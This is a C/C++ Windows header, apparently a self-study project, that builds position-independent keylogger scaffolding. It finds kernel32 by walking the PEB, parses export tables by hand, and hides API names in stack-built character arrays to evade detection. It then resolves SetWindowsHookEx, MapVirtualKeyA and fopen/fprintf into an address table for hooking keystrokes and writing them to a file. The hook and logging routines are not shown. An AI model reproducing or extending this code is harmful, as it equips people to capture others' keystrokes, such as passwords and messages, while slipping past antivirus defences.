#pragma once
#include <Windows.h>
#include <stdio.h>
#include <thread>
#pragma code_seg(".text")

__declspec(allocate(".text"))
wchar_t kernel32_str[] = L"kernel32.dll";

__declspec(allocate(".text"))
char load_lib_str[] = "LoadLibraryA";

//======================================================================================================
#ifndef __NTDLL_H__
#ifndef TO_LOWERCASE
#define TO_LOWERCASE(out, c1) (out = (c1 <='Z' && c1>= 'A') ? c1 = ((c1 - 'A') + 'a') : c1)
#endif // TO_LOWERCASE

#pragma pack(push, 1)
typedef struct _UNICODE_STRING {
	USHORT Length;
	USHORT MaximumLength;
	PWSTR Buffer;
} UNICODE_STRING, * PUNICODE_STRING;
#pragma pack(pop)

#pragma pack(push, 1)
typedef struct _PEB_LDR_DATA {
	ULONG Length;
	BOOLEAN Initialized;
	HANDLE SsHandle;
	LIST_ENTRY InLoadOrderModuleList;
	LIST_ENTRY InMemoryOrderModuleList;
	LIST_ENTRY InInitializationOrderModuleList;
	PVOID EntryInProgress;
} PEB_LDR_DATA, * PPEB_LDR_DATA;
#pragma pack(pop)

#pragma pack(push, 1)
typedef struct _LDR_DATA_TABLE_ENTRY {
	LIST_ENTRY InLoadOrderModuleList;
	LIST_ENTRY InMemoryOrderModuleList;
	LIST_ENTRY InInitializationOrderModuleList;
	void* BaseAddress;
	void* EntryPoint;
	ULONG SizeOfImage;
	UNICODE_STRING FullDllName;
	UNICODE_STRING BaseDllName;
	ULONG Flags;
	SHORT LoadCount;
	SHORT TlsIndex;
	HANDLE SectionHandle;
	ULONG CheckSUm;
	ULONG TimeDateStamp;
} LDR_DATA_TABLE_ENTRY, * PLDR_DATA_TABLE_ENTRY;
#pragma pack(pop)

#pragma pack(push, 1)
typedef struct _PEB
{
	BOOLEAN InheritedAddressSpace;
	BOOLEAN ReadImageFileExecOptions;
	BOOLEAN BeingDebugged;
	BOOLEAN SpareBool;
	HANDLE Mutant;

	PVOID ImageBaseAddress;
	PPEB_LDR_DATA Ldr;
} PEB, * PPEB;
#pragma pack(pop)



#pragma pack(push, 1)
typedef struct _ADDRESS_TABLE {
	LPVOID base; // kernel32
	HMODULE(WINAPI* _LoadLibraryA)(LPCSTR lpLibFileName);
	FARPROC(WINAPI* _GetProcAddress)(HMODULE hModule, LPCSTR lpProcName);

	LPVOID msvcrt;
	FILE* (__cdecl* _fopen) (const char*, const char*);
	int(__cdecl* _fprintf)(FILE*, const char*, ...);
	int(__cdecl* _fclose)(FILE*);

	LPVOID u32_dll;
	HHOOK(WINAPI* _SetWindowsHookEx)(int, HOOKPROC, HINSTANCE, DWORD);
	BOOL(WINAPI* _GetMessage)(LPMSG, HWND, UINT, UINT);
	BOOL(WINAPI* _TranslateMessage) (const MSG*);
	LRESULT(WINAPI* _DispatchMessage) (const MSG*);
	UINT(WINAPI* _MapVirtualKeyA)(UINT, UINT);

	// Variables
	BOOL runThread = TRUE;
	HHOOK hookHandle = NULL;
	MSG msg;
}ADDRESS_TABLE;
#pragma pack(pop)

#endif //__NTDLL_H__
inline LPVOID get_module_by_name(WCHAR* module_name) {
	PPEB peb = NULL;
#if defined(_WIN64)
	peb = (PPEB)__readgsqword(0x60); // Get the TEB in GS, move 60 bytes to obtain PEB.
#else
	peb = (PPEB)__readfsdword(0x30);
#endif
	PPEB_LDR_DATA ldr = peb->Ldr;
	LIST_ENTRY list = ldr->InLoadOrderModuleList;
	PLDR_DATA_TABLE_ENTRY Flink = *((PLDR_DATA_TABLE_ENTRY*)(&list));
	PLDR_DATA_TABLE_ENTRY curr_module = Flink;
	while (curr_module != NULL && curr_module->BaseAddress != NULL) {
		if (curr_module->BaseDllName.Buffer == NULL) continue;
		WCHAR* curr_name = curr_module->BaseDllName.Buffer;
		size_t i = 0;
		// perform a strcmp.
		for (i = 0; module_name[i] != 0 && curr_name[i] != 0; i++) {
			WCHAR c1, c2;
			TO_LOWERCASE(c1, module_name[i]);
			TO_LOWERCASE(c2, curr_name[i]);
			if (c1 != c2) {
				break;
			}
		}
		if (module_name[i] == 0 && curr_name[i] == 0) {
			return curr_module->BaseAddress;
		}
		curr_module = (PLDR_DATA_TABLE_ENTRY)curr_module->InLoadOrderModuleList.Flink;
	}
	return NULL;
}
inline LPVOID get_func_by_name(LPVOID module, char* func_name) {
	IMAGE_DOS_HEADER* idh = (IMAGE_DOS_HEADER*)module;
	if (idh->e_magic != IMAGE_DOS_SIGNATURE) {
		return NULL;
	}
	IMAGE_NT_HEADERS64* ntHeaders = (IMAGE_NT_HEADERS64*)((BYTE*)module + idh->e_lfanew);
	IMAGE_DATA_DIRECTORY exportDirectory = ntHeaders->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
	if (exportDirectory.VirtualAddress == NULL) {
		return NULL;
	}
	DWORD exportAddress = exportDirectory.VirtualAddress;
	IMAGE_EXPORT_DIRECTORY* exportDescriptor = (IMAGE_EXPORT_DIRECTORY*)(exportAddress + (DWORD_PTR)module);
	DWORD functionListRVA = exportDescriptor->AddressOfFunctions;
	DWORD functionNamesListRVA = exportDescriptor->AddressOfNames;
	DWORD namesOrdinalListRVA = exportDescriptor->AddressOfNameOrdinals;
	SIZE_T namesCount = exportDescriptor->NumberOfNames;
	for (SIZE_T i = 0; i < namesCount; ++i) {
		DWORD* nameRVA = (DWORD*)((BYTE*)module + functionNamesListRVA + i * sizeof(DWORD));
		WORD* nameIndex = (WORD*)((BYTE*)module + namesOrdinalListRVA + i * sizeof(WORD));
		DWORD* functionRVA = (DWORD*)((BYTE*)module + functionListRVA + (*nameIndex) * sizeof(DWORD));
		CHAR* currentName = (CHAR*)(*nameRVA + (BYTE*)module);

		CHAR* originalFunctionName = func_name; // preserve original array
		while (*func_name && (*func_name == *currentName)) {
			++func_name;
			++currentName;
		}
		if (*func_name != *currentName) {
			func_name = originalFunctionName;
			continue;
		}
		return (BYTE*)module + (*functionRVA);
	}
	return NULL;
}



int InitAddressTable(ADDRESS_TABLE *at) {
	// Stack based constants
	BOOL runThread = TRUE;
	HHOOK hookHandle = NULL;
	MSG msg;
	// Stack based strings for libraries 
	wchar_t kernel32_dll_name[] = { 'k','e','r','n','e','l','3','2','.','d','l','l', 0 };
	char user32_dll_name[] = { 'u','s','e','r','3','2','.','d','l','l', 0 };
	char msvcrt_dll_name[] = { 'm','s','v','c','r','t','.','d','l','l', 0 };
	// Stack based strings for API calls
	char load_lib_name[] = { 'L','o','a','d','L','i','b','r','a','r','y','A',0 };
	char get_proc_name[] = { 'G','e','t','P','r','o','c','A','d','d','r','e','s','s', 0 };
	char message_box_name[] = { 'M','e','s','s','a','g','e','B','o','x','W', 0 };
	char fopen_name[] = { 'f','o','p','e','n',0 };
	char fprintf_name[] = { 'f','p','r','i','n', 't', 'f', 0 };
	char fclose_name[] = { 'f','c','l','o','s', 'e' ,0 };
	char map_virtual_key_a_name[] = { 'M','a','p','V','i','r','t','u','a','l','K','e','y','A',0 };
	char set_windows_hook_ex[] = { 'S','e','t','W','i','n','d','o','w','s','H','o','o','k','E','x',0 };
	char get_message[] = { 'G','e','t','M','e','s','s','a','g','e',0 };
	char translate_message_name[] = { 'T','r','a','n','s','l','a','t','e','M','e','s','s','a','g','e',0 };
	char dispatch_message_name[] = { 'D','i','s','p','a','t','c','h','M','e','s','s','a','g','e',0 };



	// stack based strings to be passed to the messagebox with win api
	wchar_t msg_content[] = { 'H','e','l','l','o', ' ', 'W','o','r','l','d','!', 0 };
	wchar_t msg_title[] = { 'D','e','m','o','!',0 };


	// resolve kernel32 image base
	LPVOID base = get_module_by_name((const LPWSTR)kernel32_dll_name);

	if (!base) {
		return -1;
	}

	LPVOID load_lib = get_func_by_name(base, load_lib_name);
	LPVOID get_proc = get_func_by_name(base, get_proc_name);


	if (!load_lib || !get_proc) {
		return -2;
	}
	// _LoadLibraryA is the variable name
	// * Means variable is a pointer
	// WINAPI specifies calling convention
	// HMODULE is the function's return type
	// (LPCSTR lpLibFileName) means the function takes one LPCSTR param
	// (HMODULE (WINAPI*)(LPCSTR)) is the caste on the RH.
	// Interpret load_lib as a ptr to fcn w/ signature:
	//                     HMODULE WINAPI (LPCSTR)
	HMODULE(WINAPI * _LoadLibraryA)(LPCSTR lpLibFileName) = (HMODULE(WINAPI*)(LPCSTR)) load_lib;
	// Next one, get_proc as an exercise, did it myself:
	FARPROC(WINAPI * _GetProcAddress)(HMODULE hModule, LPCSTR lpProcName) = (FARPROC(WINAPI*)(HMODULE, LPCSTR)) get_proc;

	// load user32.dll
	LPVOID u32_dll = _LoadLibraryA(user32_dll_name);
	// Load SetWindowsHookEx
	HHOOK(WINAPI * _SetWindowsHookEx)(int idHook, HOOKPROC lpfn, HINSTANCE hmod, DWORD dwThreadId) = (HHOOK(WINAPI*) (int, HOOKPROC, HINSTANCE, DWORD))  _GetProcAddress((HMODULE)u32_dll, (LPCSTR)set_windows_hook_ex);
	// Load MapVirtualKeyA
	UINT(WINAPI * _MapVirtualKeyA)(UINT uCode, UINT uMapType) = (UINT(WINAPI*) (UINT, UINT)) _GetProcAddress((HMODULE)u32_dll, (LPCSTR)map_virtual_key_a_name);
	// Load GetMessage
	BOOL(WINAPI * _GetMessage)(LPMSG lpMsg, HWND hWnd, UINT wMsgFilterMin, UINT wMsgFilterMax) = (BOOL(WINAPI*) (LPMSG, HWND, UINT, UINT)) _GetProcAddress((HMODULE)u32_dll, (LPCSTR)get_message);
	// Load TranslateMessage
	BOOL(WINAPI * _TranslateMessage) (const MSG * lpMsg) = (BOOL(WINAPI*) (const MSG*)) _GetProcAddress((HMODULE)u32_dll, (LPCSTR)translate_message_name);
	//Load DispatchMessage
	LRESULT(WINAPI * _DispatchMessage) (const MSG * lpMsg) = (LRESULT(WINAPI*) (const MSG*)) _GetProcAddress((HMODULE)u32_dll, (LPCSTR)dispatch_message_name);


	// load msvcrt.dll
	LPVOID msvcrt = _LoadLibraryA(msvcrt_dll_name);
	// Load fopen, fclose, and fprintf
	FILE* (__cdecl * _fopen)(const char* _FileName, const char* _Mode) = (FILE * (__cdecl*) (const char*, const char*)) _GetProcAddress((HMODULE)msvcrt, (LPCSTR)fopen_name);
	int(__cdecl * _fprintf)(FILE * _Stream, const char* _Format, ...) = (int(__cdecl*) (FILE*, const char*, ...)) _GetProcAddress((HMODULE)msvcrt, (LPCSTR)fprintf_name);
	int(__cdecl * _fclose)(FILE * _Stream) = (int(__cdecl*) (FILE*)) _GetProcAddress((HMODULE)msvcrt, (LPCSTR)fclose_name);

	if (!_LoadLibraryA || !_GetProcAddress ||
		!_SetWindowsHookEx || !_MapVirtualKeyA ||
		!_GetMessage || !_TranslateMessage ||
		!_DispatchMessage ||
		!_fopen || !_fprintf || !_fclose) {
		return -3;
	}
	

	at->base = base;
	at->_LoadLibraryA = _LoadLibraryA;
	at->_GetProcAddress = _GetProcAddress;

	at->msvcrt = msvcrt;
	at->_fopen = _fopen;
	at->_fprintf = _fprintf;
	at->_fclose = _fclose;

	at->u32_dll = u32_dll;
	at->_SetWindowsHookEx = _SetWindowsHookEx;
	at->_GetMessage = _GetMessage;
	at->_TranslateMessage = _TranslateMessage;
	at->_DispatchMessage = _DispatchMessage;
	at->_MapVirtualKeyA = _MapVirtualKeyA;

	at->runThread = TRUE;
	at->hookHandle = NULL;
	return 0;
}


